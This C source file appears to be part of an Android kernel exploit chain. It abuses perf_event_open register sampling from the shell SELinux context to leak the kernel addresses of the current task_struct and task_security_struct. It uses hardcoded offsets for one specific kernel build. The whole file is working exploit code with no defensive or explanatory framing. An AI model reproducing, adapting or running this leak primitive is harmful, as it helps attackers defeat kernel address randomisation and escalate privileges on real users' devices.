/* Exact .305 read-only task_security_struct pointer witness. */
#define _GNU_SOURCE
#include "tasksec_capture.h"

#include "target.h"

#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define TASKSEC_PERF_PAGES 128U
#define TASKSEC_MAX_VOTES 16U
#define TASKSEC_MAX_CALLS 1000000U
#define TASKSEC_MAX_ELAPSED_NS 12000000000LL

struct tasksec_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *data;
    size_t data_size, map_size;
};

struct tasksec_vote {
    uint64_t pointer;
    unsigned count;
};

struct tasksec_evidence {
    struct tasksec_vote votes[TASKSEC_MAX_VOTES];
    unsigned used, hits, samples, lost, malformed, throttled;
};

static void ring_copy(void *dst, const struct tasksec_ring *ring,
                      uint64_t at, size_t length) {
    size_t first = ring->data_size - (size_t)(at % ring->data_size);
    if (first > length) first = length;
    memcpy(dst, ring->data + at % ring->data_size, first);
    if (first < length)
        memcpy((unsigned char *)dst + first, ring->data, length - first);
}

static int pc_pair_ok(uint64_t ip, uint64_t pc) {
    uint64_t distance = ip > pc ? ip - pc : pc - ip;
    uint64_t lo0 = kaddr(OFF_TASKSEC_READY0_LO);
    uint64_t hi0 = kaddr(OFF_TASKSEC_READY0_HI);
    uint64_t lo1 = kaddr(OFF_TASKSEC_READY1_LO);
    uint64_t hi1 = kaddr(OFF_TASKSEC_READY1_HI);
    int same_first = ip >= lo0 && ip < hi0 && pc >= lo0 && pc < hi0;
    int same_second = ip >= lo1 && ip < hi1 && pc >= lo1 && pc < hi1;
    return (same_first || same_second) && !(ip & 3U) && !(pc & 3U) &&
           distance <= 16U;
}

static int direct_tasksec_pointer(uint64_t pointer) {
    const uint64_t bytes = TAS305_LINEAR_END - TAS305_LINEAR_START;
    return pointer >= TAS305_LINEAR_START && pointer <= UINT64_MAX - 23U &&
           pointer - TAS305_LINEAR_START < bytes &&
           pointer + 23U - TAS305_LINEAR_START < bytes &&
           !(pointer & 7U);
}

static void add_vote(struct tasksec_evidence *evidence, uint64_t pointer) {
    evidence->hits++;
    for (unsigned i = 0; i < evidence->used; i++) {
        if (evidence->votes[i].pointer == pointer) {
            evidence->votes[i].count++;
            return;
        }
    }
    if (evidence->used < TASKSEC_MAX_VOTES)
        evidence->votes[evidence->used++] =
            (struct tasksec_vote){pointer, 1};
    else
        evidence->malformed++;
}

static void drain_ring(struct tasksec_ring *ring,
                       struct tasksec_evidence *evidence) {
    uint64_t head = __atomic_load_n(&ring->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = ring->meta->data_tail;
    if (head < tail || head - tail > ring->data_size) {
        evidence->lost++;
        tail = head;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header header;
        ring_copy(&header, ring, tail, sizeof(header));
        if (header.size < sizeof(header) || header.size > ring->data_size ||
            header.size > head - tail) {
            evidence->malformed++;
            tail = head;
            break;
        }
        if (header.type == PERF_RECORD_SAMPLE) {
            evidence->samples++;
            if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                    PERF_RECORD_MISC_KERNEL &&
                header.size != sizeof(header) + 32U) {
                evidence->malformed++;
            } else if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                           PERF_RECORD_MISC_KERNEL) {
                uint64_t values[4]; /* IP, ABI, x22, PC */
                ring_copy(values, ring, tail + sizeof(header),
                          sizeof(values));
                if (values[1] != PERF_SAMPLE_REGS_ABI_64) {
                    evidence->malformed++;
                } else if (pc_pair_ok(values[0], values[3]) &&
                           direct_tasksec_pointer(values[2])) {
                    add_vote(evidence, values[2]);
                }
            }
        } else if (header.type == PERF_RECORD_LOST ||
                   header.type == PERF_RECORD_LOST_SAMPLES) {
            evidence->lost++;
        } else if (header.type == PERF_RECORD_THROTTLE ||
                   header.type == PERF_RECORD_UNTHROTTLE) {
            evidence->throttled++;
        }
        tail += header.size;
    }
    if (tail != head) {
        evidence->malformed++;
        tail = head;
    }
    __atomic_store_n(&ring->meta->data_tail, tail, __ATOMIC_RELEASE);
}

static void close_ring(struct tasksec_ring *ring) {
    if (!ring) return;
    if (ring->fd >= 0) (void)ioctl(ring->fd, PERF_EVENT_IOC_DISABLE, 0);
    if (ring->meta && ring->meta != MAP_FAILED)
        (void)munmap(ring->meta, ring->map_size);
    if (ring->fd >= 0) (void)close(ring->fd);
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
}

static int start_ring(struct tasksec_ring *ring) {
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = PERF_ATTR_SIZE_VER4;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 10007;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 22) | (1ULL << 32);
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    ring->fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1,
                            PERF_FLAG_FD_CLOEXEC);
    if (ring->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page != 4096) {
        errno = EINVAL;
        close_ring(ring);
        return -1;
    }
    ring->map_size = (size_t)page * (TASKSEC_PERF_PAGES + 1U);
    ring->meta = mmap(NULL, ring->map_size, PROT_READ | PROT_WRITE,
                      MAP_SHARED, ring->fd, 0);
    if (ring->meta == MAP_FAILED) {
        close_ring(ring);
        return -1;
    }
    ring->data = (const unsigned char *)ring->meta + page;
    ring->data_size = (size_t)page * TASKSEC_PERF_PAGES;
    if ((ring->meta->data_offset == 0) != (ring->meta->data_size == 0)) {
        errno = EINVAL;
        close_ring(ring);
        return -1;
    }
    if (ring->meta->data_offset) {
        if (ring->meta->data_offset >= ring->map_size ||
            ring->meta->data_size >
                ring->map_size - ring->meta->data_offset) {
            errno = EINVAL;
            close_ring(ring);
            return -1;
        }
        ring->data = (const unsigned char *)ring->meta +
                     ring->meta->data_offset;
        ring->data_size = ring->meta->data_size;
    }
    if (ioctl(ring->fd, PERF_EVENT_IOC_RESET, 0) ||
        ioctl(ring->fd, PERF_EVENT_IOC_ENABLE, 0)) {
        close_ring(ring);
        return -1;
    }
    return 0;
}

static int read_current_attr_once(void) {
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    char value[96] = {0};
    ssize_t got = read(fd, value, sizeof(value) - 1U);
    int saved = errno;
    int close_result = close(fd);
    errno = saved;
    if (got <= 0 || close_result != 0) return -1;
    value[got] = 0;
    value[strcspn(value, "\r\n")] = 0;
    return strcmp(value, "u:r:shell:s0") == 0 ? 0 : -1;
}

int capture_current_tasksec(uint64_t *tasksec_out) {
    if (!tasksec_out || !tas305_kernel_ptr(g_text_base)) return -1;
    *tasksec_out = 0;
    struct tasksec_ring ring;
    if (start_ring(&ring)) return -1;
    struct tasksec_evidence evidence = {0};
    struct timespec start, now;
    if (clock_gettime(CLOCK_MONOTONIC, &start)) {
        close_ring(&ring);
        return -1;
    }
    unsigned calls = 0, failures = 0;
    for (; calls < TASKSEC_MAX_CALLS; calls++) {
        if (read_current_attr_once()) failures++;
        if ((calls & 127U) == 127U) {
            drain_ring(&ring, &evidence);
            if (clock_gettime(CLOCK_MONOTONIC, &now)) {
                failures++;
                break;
            }
            int64_t elapsed = (int64_t)(now.tv_sec - start.tv_sec) *
                                  1000000000LL +
                              (int64_t)now.tv_nsec - start.tv_nsec;
            if (elapsed < 0 || elapsed >= TASKSEC_MAX_ELAPSED_NS) break;
        }
    }
    if (ioctl(ring.fd, PERF_EVENT_IOC_DISABLE, 0)) failures++;
    drain_ring(&ring, &evidence);
    close_ring(&ring);

    struct tasksec_vote best = {0};
    for (unsigned i = 0; i < evidence.used; i++)
        if (evidence.votes[i].count > best.count) best = evidence.votes[i];
    int ok = !failures && !evidence.lost && !evidence.malformed &&
             evidence.used == 1 && best.pointer && best.count >= 3;
    printf("TASKSEC_CAPTURE calls=%u samples=%u hits=%u unique=%u "
           "pointer=0x%016llx votes=%u lost=%u malformed=%u "
           "throttle=%u ok=%d\n",
           calls, evidence.samples, evidence.hits, evidence.used,
           (unsigned long long)best.pointer, best.count, evidence.lost,
           evidence.malformed, evidence.throttled, ok);
    if (ok) *tasksec_out = best.pointer;
    return ok ? 0 : -1;
}

struct task_identity_evidence {
    struct tasksec_vote task_votes[TASKSEC_MAX_VOTES];
    struct tasksec_vote tasksec_votes[TASKSEC_MAX_VOTES];
    unsigned task_used, tasksec_used;
    unsigned task_hits, tasksec_hits;
    unsigned samples, lost, malformed, throttled;
};

enum identity_pc_kind {
    IDENTITY_PC_NONE = 0,
    IDENTITY_PC_TASK = 1,
    IDENTITY_PC_TASKSEC = 2,
};

static unsigned identity_pc_kind(uint64_t ip, uint64_t pc) {
    if (ip != pc || (ip & 3U)) return IDENTITY_PC_NONE;
    unsigned kind = IDENTITY_PC_NONE;
    if (ip >= kaddr(0x009154e4ULL) && ip < kaddr(0x00915544ULL))
        kind |= IDENTITY_PC_TASK;
    if ((ip >= kaddr(0x00915538ULL) &&
         ip < kaddr(0x0091553cULL)) ||
        (ip >= kaddr(0x00915578ULL) &&
         ip < kaddr(0x009155f8ULL)))
        kind |= IDENTITY_PC_TASKSEC;
    return kind;
}

static int direct_task_pointer(uint64_t pointer) {
    const uint64_t bytes = TAS305_LINEAR_END - TAS305_LINEAR_START;
    return pointer >= TAS305_LINEAR_START &&
           pointer <= UINT64_MAX - 0xd18U &&
           pointer - TAS305_LINEAR_START < bytes &&
           pointer + 0xd18U - TAS305_LINEAR_START < bytes &&
           !(pointer & 7U);
}

static void add_identity_vote(struct tasksec_vote votes[TASKSEC_MAX_VOTES],
                              unsigned *used, unsigned *hits,
                              unsigned *malformed, uint64_t pointer) {
    (*hits)++;
    for (unsigned i = 0; i < *used; ++i) {
        if (votes[i].pointer == pointer) {
            votes[i].count++;
            return;
        }
    }
    if (*used < TASKSEC_MAX_VOTES) {
        votes[(*used)++] = (struct tasksec_vote){pointer, 1U};
    } else {
        (*malformed)++;
    }
}

static void drain_identity_ring(struct tasksec_ring *ring,
                                struct task_identity_evidence *evidence) {
    uint64_t head = __atomic_load_n(&ring->meta->data_head,
                                    __ATOMIC_ACQUIRE);
    uint64_t tail = ring->meta->data_tail;
    if (head < tail || head - tail > ring->data_size) {
        evidence->lost++;
        tail = head;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header header;
        ring_copy(&header, ring, tail, sizeof(header));
        if (header.size < sizeof(header) || header.size > ring->data_size ||
            header.size > head - tail) {
            evidence->malformed++;
            tail = head;
            break;
        }
        if (header.type == PERF_RECORD_SAMPLE) {
            evidence->samples++;
            if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                    PERF_RECORD_MISC_KERNEL &&
                header.size != sizeof(header) + 40U) {
                evidence->malformed++;
            } else if ((header.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                       PERF_RECORD_MISC_KERNEL) {
                uint64_t values[5]; /* IP, ABI, x0, x22, PC */
                ring_copy(values, ring, tail + sizeof(header),
                          sizeof(values));
                if (values[1] != PERF_SAMPLE_REGS_ABI_64) {
                    evidence->malformed++;
                } else {
                    unsigned kind = identity_pc_kind(values[0], values[4]);
                    if (kind & IDENTITY_PC_TASK) {
                        if (!direct_task_pointer(values[2])) {
                            evidence->malformed++;
                        } else {
                            add_identity_vote(
                                evidence->task_votes, &evidence->task_used,
                                &evidence->task_hits, &evidence->malformed,
                                values[2]);
                        }
                    }
                    if (kind & IDENTITY_PC_TASKSEC) {
                        if (!direct_tasksec_pointer(values[3])) {
                            evidence->malformed++;
                        } else {
                            add_identity_vote(
                                evidence->tasksec_votes,
                                &evidence->tasksec_used,
                                &evidence->tasksec_hits,
                                &evidence->malformed, values[3]);
                        }
                    }
                }
            }
        } else if (header.type == PERF_RECORD_LOST ||
                   header.type == PERF_RECORD_LOST_SAMPLES) {
            evidence->lost++;
        } else if (header.type == PERF_RECORD_THROTTLE ||
                   header.type == PERF_RECORD_UNTHROTTLE) {
            evidence->throttled++;
        }
        tail += header.size;
    }
    if (tail != head) {
        evidence->malformed++;
        tail = head;
    }
    __atomic_store_n(&ring->meta->data_tail, tail, __ATOMIC_RELEASE);
}

static int start_identity_ring(struct tasksec_ring *ring) {
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = PERF_ATTR_SIZE_VER4;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 10007;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 0) | (1ULL << 22) | (1ULL << 32);
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    ring->fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1,
                            PERF_FLAG_FD_CLOEXEC);
    if (ring->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page != 4096) {
        errno = EINVAL;
        close_ring(ring);
        return -1;
    }
    ring->map_size = (size_t)page * (TASKSEC_PERF_PAGES + 1U);
    ring->meta = mmap(NULL, ring->map_size, PROT_READ | PROT_WRITE,
                      MAP_SHARED, ring->fd, 0);
    if (ring->meta == MAP_FAILED) {
        close_ring(ring);
        return -1;
    }
    ring->data = (const unsigned char *)ring->meta + page;
    ring->data_size = (size_t)page * TASKSEC_PERF_PAGES;
    if ((ring->meta->data_offset == 0) != (ring->meta->data_size == 0)) {
        errno = EINVAL;
        close_ring(ring);
        return -1;
    }
    if (ring->meta->data_offset) {
        if (ring->meta->data_offset >= ring->map_size ||
            ring->meta->data_size >
                ring->map_size - ring->meta->data_offset) {
            errno = EINVAL;
            close_ring(ring);
            return -1;
        }
        ring->data = (const unsigned char *)ring->meta +
                     ring->meta->data_offset;
        ring->data_size = ring->meta->data_size;
    }
    if (ioctl(ring->fd, PERF_EVENT_IOC_RESET, 0) ||
        ioctl(ring->fd, PERF_EVENT_IOC_ENABLE, 0)) {
        close_ring(ring);
        return -1;
    }
    return 0;
}

int capture_current_task_identity(uint64_t *task_out,
                                  uint64_t *tasksec_out) {
    if (!task_out || !tasksec_out || !tas305_kernel_ptr(g_text_base))
        return -1;
    *task_out = 0;
    *tasksec_out = 0;
    struct tasksec_ring ring;
    if (start_identity_ring(&ring)) return -1;
    struct task_identity_evidence evidence = {0};
    struct timespec start, now;
    if (clock_gettime(CLOCK_MONOTONIC, &start)) {
        close_ring(&ring);
        return -1;
    }
    unsigned calls = 0, failures = 0;
    for (; calls < TASKSEC_MAX_CALLS; ++calls) {
        if (read_current_attr_once()) failures++;
        if ((calls & 127U) == 127U) {
            drain_identity_ring(&ring, &evidence);
            if (clock_gettime(CLOCK_MONOTONIC, &now)) {
                failures++;
                break;
            }
            int64_t elapsed = (int64_t)(now.tv_sec - start.tv_sec) *
                                  1000000000LL +
                              (int64_t)now.tv_nsec - start.tv_nsec;
            if (elapsed < 0 || elapsed >= TASKSEC_MAX_ELAPSED_NS) break;
        }
    }
    if (ioctl(ring.fd, PERF_EVENT_IOC_DISABLE, 0)) failures++;
    drain_identity_ring(&ring, &evidence);
    close_ring(&ring);

    struct tasksec_vote best_task = {0}, best_tasksec = {0};
    for (unsigned i = 0; i < evidence.task_used; ++i)
        if (evidence.task_votes[i].count > best_task.count)
            best_task = evidence.task_votes[i];
    for (unsigned i = 0; i < evidence.tasksec_used; ++i)
        if (evidence.tasksec_votes[i].count > best_tasksec.count)
            best_tasksec = evidence.tasksec_votes[i];
    int ok = !failures && !evidence.lost && !evidence.malformed &&
             evidence.task_used == 1 && evidence.tasksec_used == 1 &&
             best_task.pointer && best_tasksec.pointer &&
             best_task.count >= 3 && best_tasksec.count >= 3;
    printf("TASK_IDENTITY_CAPTURE calls=%u samples=%u "
           "task_hits=%u task_unique=%u task=0x%016llx task_votes=%u "
           "tasksec_hits=%u tasksec_unique=%u tasksec=0x%016llx "
           "tasksec_votes=%u lost=%u malformed=%u throttle=%u ok=%d\n",
           calls, evidence.samples, evidence.task_hits, evidence.task_used,
           (unsigned long long)best_task.pointer, best_task.count,
           evidence.tasksec_hits, evidence.tasksec_used,
           (unsigned long long)best_tasksec.pointer, best_tasksec.count,
           evidence.lost,
           evidence.malformed, evidence.throttled, ok);
    if (ok) {
        *task_out = best_task.pointer;
        *tasksec_out = best_tasksec.pointer;
    }
    return ok ? 0 : -1;
}
